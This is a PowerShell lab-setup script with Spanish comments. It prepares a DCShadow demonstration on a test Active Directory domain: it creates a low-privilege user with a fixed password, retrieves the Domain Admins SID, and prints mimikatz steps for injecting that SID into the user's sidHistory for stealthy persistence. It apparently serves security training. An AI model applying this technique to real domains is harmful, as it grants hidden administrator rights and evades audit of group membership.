#requires -RunAsAdministrator
# === EJECUTAR EN: DC01 (como Domain Admin) ===
# DCShadow NO es una mala config: presupone privilegios altos (DA o los derechos de replicacion
# delegados). Registra TEMPORALMENTE un "DC falso" y EMPUJA cambios al directorio via replicacion
# (DRSUAPI), saltandose el registro de cambios normal -> persistencia SIGILOSA. Demo clasica:
# inyectar el SID de 'Domain Admins' (RID 512) en el SIDHistory de un usuario sin privilegios,
# que pasa a tener derechos de DA SIN estar en el grupo (no salta en los miembros del grupo).
# Dominio AD de laboratorio AISLADO. Solo educativo.
param(
    [string]$User = 'lowpriv',
    [string]$Pass = 'P@ssw0rd123!'
)
$ErrorActionPreference = 'Stop'
Import-Module ActiveDirectory

if (-not (Get-ADUser -Filter "sAMAccountName -eq '$User'" -ErrorAction SilentlyContinue)) {
    New-ADUser -Name $User -SamAccountName $User -Enabled $true `
        -AccountPassword (ConvertTo-SecureString $Pass -AsPlainText -Force) -PasswordNeverExpires $true
    Write-Host "[+] Usuario $User / $Pass creado (objetivo de la inyeccion)." -ForegroundColor Green
}

$daSid = (Get-ADGroup 'Domain Admins').SID.Value
Write-Host "`n[i] SID de 'Domain Admins' (valor a inyectar) : $daSid" -ForegroundColor Yellow
Write-Host "[i] DCShadow necesita DOS instancias de mimikatz en un equipo del dominio:" -ForegroundColor Yellow
Write-Host "      #1 como SYSTEM  (PsExec64.exe -s -i mimikatz.exe) -> define el cambio y abre el DC falso" -ForegroundColor Gray
Write-Host "      #2 como Domain Admin                              -> /push para empujar el cambio" -ForegroundColor Gray
Write-Host "[i] Datos: objeto=$User  atributo=sidHistory  valor=$daSid" -ForegroundColor Yellow
Write-Host "[i] Continua con exploit.ps1 (guia paso a paso)." -ForegroundColor Yellow
